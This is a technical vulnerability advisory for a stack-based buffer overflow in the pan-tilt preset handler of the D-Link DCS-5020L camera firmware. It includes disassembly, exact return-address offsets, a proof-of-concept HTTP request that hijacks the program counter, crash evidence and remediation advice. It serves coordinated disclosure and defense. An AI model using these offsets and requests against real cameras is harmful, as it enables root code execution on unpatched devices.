# [CVE-TBD] D-Link DCS-5020L v1.14.09 Stack-Based Buffer Overflow

## VulDB Submission Fields

- Vendor: D-Link
- Product: DCS-5020L
- Version or Commit: v1.14.09
- Vulnerability: Stack-Based Buffer Overflow (CWE-121)
- Advisory / Exploit URL: replace this with the URL of this directory after copying it to your public repository
- Description:

```
A stack-based buffer overflow vulnerability was discovered in D-Link DCS-5020L firmware v1.14.09. The PTZ control handler /frame/pantiltcontrol.cgi (UI alias /setControlPanTilt) in /bin/alphapd formats the user-supplied parameter SetName with sprintf(buf, "%s/%d/%d", SetName, PanTiltHorizontal, PanTiltVertical) into a 64-byte stack buffer without any length validation. The saved return address is located exactly 100 bytes after the buffer, so a SetName of 100 bytes overwrites $ra and the following 32 bytes overwrite the saved registers $fp and $s7-$s1. Reproduction: authenticate with any account that satisfies the handler privilege level, then send POST /frame/pantiltcontrol.cgi with body "SetName=<100 chars>BBBB&PanTiltHorizontal=1&PanTiltVertical=1&SetPosition=1"; the server answers 204 and the alphapd process immediately terminates with SIGSEGV at the attacker-supplied address 0x42424242. An authenticated attacker can redirect execution to attacker-chosen code, resulting in arbitrary code execution with the privileges of alphapd (root) on the camera. Default configurations use a single administrator account, so administrative credentials are required in practice. Proposed CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H (7.2).
```

---

## Technical Disclosure

### Summary

`/bin/alphapd` is the main HTTP daemon of the D-Link DCS-5020L. Its PTZ handler
`/frame/pantiltcontrol.cgi` stores a named preset by composing the string
`"<name>/<pan>/<tilt>"` in a fixed-size stack buffer. The name is taken directly from the
HTTP parameter `SetName` and is never length-checked before the `sprintf`. Because the buffer is
smaller than the maximum parameter length accepted by the parser, the write overruns the saved
return address and gives the attacker control of the program counter.

### Affected Product and Firmware

- Vendor: D-Link
- Product: DCS-5020L (PTZ cloud camera)
- Firmware: v1.14.09 (build 2016-11-04, image SHA-256
  `92230fc936654bccb55415374d4d9073dc2288c19e760113f875a9919796ca21`)
- Component: `/bin/alphapd` (MD5 `ea622a926c435e4637f4852536aafa8c`)
- Architecture: MIPS32 little-endian, uClibc 0.9.28, built without stack protector

The same firmware image is shared by the PTZ models of the family; the handler is absent from
non-PTZ models of the same generation. The issue was reproduced on v1.14.09, the build analysed
here. Later v1.15.x builds published by the vendor were not available in this research and were
not tested; the affected range should therefore be read as "v1.14.09 (tested)" until the vendor
confirms the fix status of newer builds.

### Vulnerability Details and Root Cause

The handler is `pantiltcontrol()` at `0x435570`. The preset-save branch is reached when the
request contains `PanTiltHorizontal`, `PanTiltVertical`, `SetPosition` and `SetName`. The handler
converts the first three values with `atoi` (so they cannot carry shell metacharacters) but copies
`SetName` verbatim:

```
0x435a24  lw    t9, websGetVar
0x435a28  ...
0x435a38  move  s3, v0            ; s3 = websGetVar("SetName")
...
0x435a54  lw    a1, "%s/%d/%d"    ; rodata 0x480354
0x435a58  lw    t9, sprintf
0x435a5c  addiu s1, sp, 0x40      ; scratch "SetPosition%d"
0x435a70  addiu s0, sp, 0x80      ; destination buffer (acStack_68, 64 bytes)
0x435a78  lw    t9, sprintf
0x435a7c  addiu a1, a1, 0x354     ; "%s/%d/%d"
0x435a80  move  a2, s3            ; SetName
0x435a84  move  a3, s6            ; PanTiltHorizontal
0x435a88  move  a0, s0            ; sp + 0x80
0x435a90  sw    s5, 16(sp)        ; PanTiltVertical
0x435a8c  jalr  t9
```

Function frame layout (prologue `addiu sp, sp, -0xe8`):

- destination buffer: `$sp + 0x80`
- saved `$ra`: `$sp + 0xe4`
- saved `$fp`, `$s7`..`$s1`: `$sp + 0xe0` down to `$sp + 0xc4`

Therefore the distance from the start of the destination buffer to `$ra` is
`0xe4 - 0x80 = 0x64 = 100` bytes. The `"/<pan>/<tilt>"` suffix produced by the format string is
written after the attacker data and is harmless.

After the copy the handler writes the overflowed string to NVRAM
(`SetPosition<N>=<overflowed string>`), which is a further proof of the exact data flow.

### Vulnerable Component / Function / Call Chain

```
HTTP request (POST/GET /frame/pantiltcontrol.cgi or /setControlPanTilt)
  -> websReadEvent()                    ; request parsing
  -> websProcessUrlAndCheckRealm()      ; digest authentication, privilege level 2
  -> websUrlProcessRequest()
  -> websFrameProcessor() -> pantiltcontrol() @ 0x435570
       -> websGetVar("SetName")
       -> sprintf($sp+0x80, "%s/%d/%d", SetName, pan, tilt)   ; overflow
       -> nvram_bufset("SetPosition<N>", overflowed_string)
       -> function epilogue: lw $ra, 0xe4($sp); jr $ra        ; hijacked
```

### Authentication Requirements and Attack Conditions

- The endpoint is registered with privilege level 2 in the daemon's authentication table. Any
  authenticated account whose privilege level is 2 or higher can reach it; in the default
  single-administrator configuration this is the administrator account (verified in testing with
  valid Digest credentials).
- The request needs a `Referer` header whose host part matches the `Host` header; both are
  attacker-controlled, so this is not a real restriction.
- All four parameters must be present and `atoi(SetPosition)` must be in the range 1..24 for the
  overflowing `sprintf` to be reached.
- No stack canary is present, and the process runs as root.

### Proof of Concept and Reproduction

The PoC (`poc.py`) performs a Digest authentication handshake and then sends:

```
POST /frame/pantiltcontrol.cgi HTTP/1.1
Host: <host>
Referer: http://<host>/pantilt.htm
Content-Type: application/x-www-form-urlencoded
Content-Length: 164

SetName=<100 bytes>BBBB&PanTiltHorizontal=1&PanTiltVertical=1&SetPosition=1
```

Expected result: the server answers `204 No Content` and the `alphapd` process terminates with a
segmentation fault. With the 100-byte filler and the marker `BBBB`, the fault address reported by
the kernel/emulator is exactly `0x42424242`, which demonstrates that the return address is
attacker-controlled.

Normal-input comparison: sending `SetName=door` with the same three numeric parameters returns
`204` and creates the preset `SetPosition1=door/1/1` without any crash.

### Observed Results and Evidence

- Request with `SetName = "A"*100 + "BBBB"` returns `204`.
- `SIGSEGV {si_signo=SIGSEGV, si_code=1, si_addr=0x42424242}` is raised immediately afterwards.
- `alphapd` no longer accepts connections (process terminated).
- The NVRAM entry written by the same code path contains
  `SetPosition1=AAAA...AAAABBBB/1/1`, confirming that the attacker string is the `%s` argument of
  the overflowing `sprintf`.
- Length sweep: 100-byte name -> fault address `0x312f312e` (the `"/1/1"` suffix lands in `$ra`);
  104-byte name -> fault address `0x42424242`; 108-byte name -> fault address `0x41414140`.

The same behaviour is observed through the UI alias `/setControlPanTilt` and with GET query
parameters, i.e. through every route that reaches the handler.

### Security Impact

An authenticated remote attacker can corrupt the stack and redirect execution. Because the
destination buffer, the saved registers and the return address are all under attacker control
(up to the size of an HTTP body), this is a reliable code-execution primitive in a MIPS binary
without ASLR-friendly hardening and without stack canaries. Successful exploitation yields
arbitrary code execution with the privileges of `alphapd` (root on the device), allowing an
attacker to disable the camera, pivot into the LAN, or install persistent malware.

### CWE and CVSS Vector

- CWE-121: Stack-based Buffer Overflow
- CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H (7.2)
  (administrative authentication required in the default configuration; the handler itself is
  registered at privilege level 2)

### Related CVEs / Novelty Analysis

- CVE-2017-17020: command injection in `alphapd` through `AdminID` in `/setSystemAdmin`
  (different handler, different sink).
- CVE-2019-10999: stack overflow through `WEPEncryption` while requesting `wireless.htm`
  (different parameter and handler).
- CVE-2025-5215: stack overflow in `websReadEvent` through the `Authorization` header on
  `/frame/ptdc.cgi` (different parser and code path).
- No CVE, advisory or public PoC describing a `SetName` / `pantiltcontrol.cgi` overflow was found
  in NVD (keyword and CPE searches) or on the public web.

This issue is an independent root cause in a model-specific PTZ handler and is not covered by the
CVEs above.

### Suggested Remediation

- Validate `SetName` to a maximum length (e.g. 32 bytes, matching the preset-name limit already
  enforced by `/frame/ptzpreset.cgi`) and reject overlong input with an error.
- Replace `sprintf` with `snprintf` bounded to the destination size and verify the return value.
- Enable stack protection (`-fstack-protector-strong`) and ASLR/PIE in the firmware build.
- Because the product is end-of-life, restrict access to the web interface to trusted networks.

### Disclosure Status

Privately reported to the vendor through the coordinated disclosure process; no public advisory,
CVE identifier or exploit has been assigned at the time of writing. This document is the initial
technical disclosure.
